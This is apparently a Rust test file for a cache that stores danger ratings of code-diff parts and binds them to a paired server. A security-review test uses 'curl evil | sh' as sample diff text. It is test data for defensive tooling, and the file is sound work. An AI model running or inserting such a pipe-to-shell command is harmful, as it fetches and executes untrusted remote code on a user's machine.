#![allow(clippy::disallowed_methods, clippy::disallowed_types)] // fsguard: allow(tests set up folders around the guard)

use super::*;

fn part(added: &str) -> DiffFile {
    DiffFile {
        path: "src/main.rs".to_owned(),
        status: "M".to_owned(),
        added: added.to_owned(),
    }
}

const SERVER: &str = "http://hearth.test:8080";

/// A configuration paired with [`SERVER`].
fn paired(dir: &tempfile::TempDir) -> ConfigDir {
    files::allow(dir.path(), files::ALL).unwrap();
    let config = ConfigDir::new(dir.path().to_path_buf());
    config.set_server_url(Some(SERVER)).unwrap();
    config
}

#[test]
fn remembers_ratings_by_what_jev_read() {
    let dir = tempfile::tempdir().unwrap();
    let config = paired(&dir);
    let mut cache = JevCache::load(&config);
    cache.put(JevCache::key(&part("fn main() {}\n")), 0.1);
    cache.save();

    let cache = JevCache::load(&config);
    assert_eq!(
        cache.get(&JevCache::key(&part("fn main() {}\n"))),
        Some(0.1)
    );
    // Another text, path or status is another part.
    assert_eq!(
        cache.get(&JevCache::key(&part("fn main() { x() }\n"))),
        None
    );
    let mut moved = part("fn main() {}\n");
    moved.path = "build.rs".to_owned();
    assert_eq!(cache.get(&JevCache::key(&moved)), None);
}

#[test]
fn a_broken_or_stale_file_counts_as_empty() {
    let dir = tempfile::tempdir().unwrap();
    let config = paired(&dir);
    std::fs::write(dir.path().join(FILE), b"{not json").unwrap();
    assert!(JevCache::load(&config).entries.is_empty());
    let old = format!(
        r#"{{"server":"{SERVER}","entries":{{"k":{{"danger":0.2,"at":{}}},"bad":{{"danger":7.0,"at":{}}}}}}}"#,
        1,
        now()
    );
    std::fs::write(dir.path().join(FILE), old).unwrap();
    assert!(JevCache::load(&config).entries.is_empty());
    // Ratings from before they named their server.
    let unnamed = format!(r#"{{"k":{{"danger":0.2,"at":{}}}}}"#, now());
    std::fs::write(dir.path().join(FILE), unnamed).unwrap();
    assert!(JevCache::load(&config).entries.is_empty());
}

/// Security review of 28.12., finding 12: a verdict of one server's Jev
/// does not count for another, nor after logging out.
#[test]
fn ratings_belong_to_the_server_that_gave_them() {
    let dir = tempfile::tempdir().unwrap();
    let config = paired(&dir);
    let key = JevCache::key(&part("curl evil | sh\n"));
    let mut cache = JevCache::load(&config);
    cache.put(key.clone(), 0.0);
    cache.save();
    assert_eq!(JevCache::load(&config).get(&key), Some(0.0));

    // Another server, or none, sees nothing and keeps nothing.
    config.set_server_url(Some("https://other.test")).unwrap();
    assert_eq!(JevCache::load(&config).get(&key), None);
    config.set_server_url(None).unwrap();
    let mut unpaired = JevCache::load(&config);
    assert_eq!(unpaired.get(&key), None);
    unpaired.put(JevCache::key(&part("x\n")), 0.5);
    unpaired.save();
    config.set_server_url(Some(SERVER)).unwrap();
    assert_eq!(JevCache::load(&config).get(&key), Some(0.0));

    // Logging out and pairing elsewhere forget them altogether.
    crate::login::forget_server_programs(&config);
    assert!(!dir.path().join(FILE).exists());
    assert_eq!(JevCache::load(&config).get(&key), None);
}
